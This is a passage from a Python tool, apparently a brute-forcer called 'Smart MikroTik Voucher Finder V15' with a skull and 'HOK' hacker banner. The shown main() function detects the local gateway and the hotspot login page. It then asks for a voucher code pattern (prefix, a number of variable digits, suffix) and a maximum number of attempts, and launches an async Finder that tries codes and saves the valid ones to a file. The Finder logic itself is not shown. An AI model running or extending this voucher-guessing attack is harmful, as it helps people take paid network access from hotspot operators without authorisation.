    \          $$$$$$$$$$$$$$$$
     \        $$$$$$$$$$$$$$$$'
     /        $$$$$$$$$$$$$$$$'
    |         $$$$$$$$$$$$$$$$'
    |         $$$$$$$$$$$$$$$$'
    |          $$$$$$$$$$$$$$'
     \           $$$$$$$$$$$'
      \           "$$$$$$$$"
       \            $$$$$$"
        ".           $$$$
          "-.     $"
             """-.
'''
    hok = r'''
      ██╗  ██╗ ██████╗ ██╗  ██╗
      ██║  ██║██╔═══██╗██║ ██╔╝
      ███████║██║   ██║█████╔╝
      ██╔══██║██║   ██║██╔═██╗
      ██║  ██║╚██████╔╝██║  ██╗
      ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═╝
'''
    print(f"{Fore.RED}{Style.BRIGHT}{skull}{Fore.RESET}")
    print(f"{Fore.CYAN}{Style.BRIGHT}{hok}{Fore.RESET}")
    print(f"{Fore.CYAN}{'═' * 62}")
    print(f"{Fore.CYAN}      Smart MikroTik Voucher Finder  —  V15")
    print(f"{Fore.CYAN}      Powered by  H  O  K")
    print(f"{Fore.CYAN}{'═' * 62}{Fore.RESET}\n")


def _ask(prompt, default):
    v = input(f"{Fore.CYAN}{prompt} [default: {default}]: {Fore.RESET}").strip()
    return v or default


# ==================== MAIN ====================
def main():
    print_banner()

    print(f"{Fore.YELLOW}[*] Detecting network...")
    gw, iface = detect_gateway()
    auto_host = gw or "t.net"
    auto_url = f"http://{gw}/" if gw else DEFAULT_TARGET

    if gw:
        print(f"{Fore.GREEN}    OK Gateway: {gw} ({iface})")
    else:
        print(f"{Fore.YELLOW}    i  Gateway not detected")

    hs_url = detect_hotspot_url_sync(gw)
    if hs_url:
        print(f"{Fore.GREEN}    OK Hotspot: {hs_url}")
        default_url = hs_url
    else:
        default_url = auto_url

    url_raw = input(
        f"{Fore.CYAN}Hotspot page URL [default: {default_url}]: {Fore.RESET}"
    ).strip()
    url = clean_url(url_raw or default_url)

    parsed = urlparse(url)
    host = parsed.hostname or "t.net"

    print(f"{Fore.YELLOW}\n[*] Network name (for files):")
    print(f"{Fore.YELLOW}    - Example: hala -> history_hala.db / valid_hala.txt")
    print(f"{Fore.YELLOW}    - Leave empty -> ({host})\n")

    name_raw = input(f"{Fore.CYAN}Network name [default: {host}]: {Fore.RESET}").strip()
    network_name = name_raw if name_raw else ""

    prefix = _ask("Prefix", DEFAULT_PREFIX)
    suffix = _ask("Suffix", DEFAULT_SUFFIX)

    try:
        var_digits = int(_ask("Variable digits", str(DEFAULT_VAR_DIGITS)))
    except ValueError:
        var_digits = DEFAULT_VAR_DIGITS

    try:
        max_attempts = int(_ask("Max attempts", str(DEFAULT_MAX_ATTEMPTS)))
    except ValueError:
        max_attempts = DEFAULT_MAX_ATTEMPTS

    slug_preview = sanitize_name(network_name) if network_name else sanitize_name(host)
    if not slug_preview:
        slug_preview = "default"

    print(f"\n{Fore.YELLOW}{'─' * 62}")
    print(f"{Fore.YELLOW}[i] URL         : {url}")
    print(f"{Fore.YELLOW}[i] Gateway     : {gw or 'unknown'}")
    print(f"{Fore.YELLOW}[i] Network name: {slug_preview}")
    print(f"{Fore.YELLOW}[i] DB file     : history_{slug_preview}.db")
    print(f"{Fore.YELLOW}[i] Output file : valid_{slug_preview}.txt")
    print(f"{Fore.YELLOW}[i] Pattern     : {prefix} + [{var_digits} digits] + {suffix}")
    print(f"{Fore.YELLOW}[i] Possibilities: {10 ** var_digits}")
    print(f"{Fore.YELLOW}{'─' * 62}\n")

    tool = Finder(url, network_name, prefix, suffix, var_digits, max_attempts)
    try:
        asyncio.run(tool.run())
    except KeyboardInterrupt:
        print(f"\n{Fore.CYAN}[*] Stopped.")


if __name__ == "__main__":
    main()
